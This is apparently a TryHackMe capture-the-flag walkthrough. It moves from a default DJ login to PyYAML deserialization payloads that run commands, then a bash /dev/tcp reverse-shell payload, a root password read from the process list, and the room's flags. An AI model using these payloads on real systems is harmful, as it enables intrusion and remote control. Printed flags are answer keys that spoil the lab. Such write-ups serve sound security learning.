[THM](https://tryhackme.com/room/hh-beachbar-d849f7f7)

Nmap scan:
```
nmap -sV -O -T4 $ip
```
output
```zsh
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp open  http    gunicorn
```

got a login page in the web
From the source code, got a comment
```html
<!-- 
staff note: the demo DJ login is still enabled for the soft opening. dj / dj -- swap this before the season starts (ticket BAR-7)
-->
```
tried dj:dj and it worked.

went to the import section 
tried to get reverse shells, got nothing

entered the script:
```
playlist:
  name: !!python/object/apply:subprocess.check_output [["whoami"]]
  songs:
    - "test"
```
output:
```
{'playlist': {'name': b'bartender\n', 'songs': ['test']}}
```
in this output, the user is `bartender`
listed the home directory
```
playlist:
  name: !!python/object/apply:subprocess.check_output [["ls","/home/bartender/"]]
  songs:
    - "test"
```
saw a user.txt file there
```
playlist:
  name: !!python/object/apply:subprocess.check_output [["head","/home/bartender/user.txt"]]
  songs:
    - "test"
```
read it
```
{'playlist': {'name': b'THM{y4ml_pl4yl1st_pwns_th3_b34ch}\n', 'songs': ['test']}}
```
got the user flag `THM{y4ml_pl4yl1st_pwns_th3_b34ch}`

start a netcat listener on port 4444
then use this yaml prev escalation exploit
```
playlist:
  name: Sunset Session
  vibe: !!python/object/new:os.system ['bash -c "bash -i >& /dev/tcp/YOUR IP/1234 0>&1"']
  tracks:
    - artist: Khruangbin
      title: Maria Tambien
    - artist: Men I Trust
      title: Show Me How
    - artist: Crumb
      title: Locket
```
got a reverse shell

did basic things
also found `jukebox` directory, which is mentioned in CTF description.
saw a filenamed `jukebox.py`
```python
#!/usr/bin/env python3

import argparse
import time

NOW_PLAYING = [
    "Khruangbin - Maria Tambien",
    "Men I Trust - Show Me How",
    "Crumb - Locket",
    "Mac DeMarco - Chamber of Reflection",
]


def main():
    parser = argparse.ArgumentParser(description="Beach Bar jukebox streamer")
    parser.add_argument("--stream-pass", required=True, help="stream backend password")
    parser.add_argument("--bitrate", default="320k")
    args = parser.parse_args()

    i = 0
    while True:
        track = NOW_PLAYING[i % len(NOW_PLAYING)]
        i += 1
        time.sleep(30)


if __name__ == "__main__":
    main()
```
ook at this code - it's a Python script that takes a `--stream-pass` argument. This means the password is passed as a command-line argument, which is visible in the process list!

checked process
```
ps aux | grep stream
```
saw the processes
```bash
root         609  0.0  0.2  20176 11704 ?        Ss   17:32   0:00 /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass SunsetSpritz2024! --bitrate 320k

bartend+    1561  0.0  0.0   7084  2168 ?        S    18:28   0:00 grep --color=auto stream
```
Look  --stream-pass `SunsetSpritz2024!`
it might be the password for the root user
```
su root
password: SunsetSpritz2024!
whoami
root
```
done, go for the flag
```
cd /root; cat root.txt
```
output:
```Flag
THM{cr3d3nt14l_r3us3_4t_th3_b34ch_b4r}
```
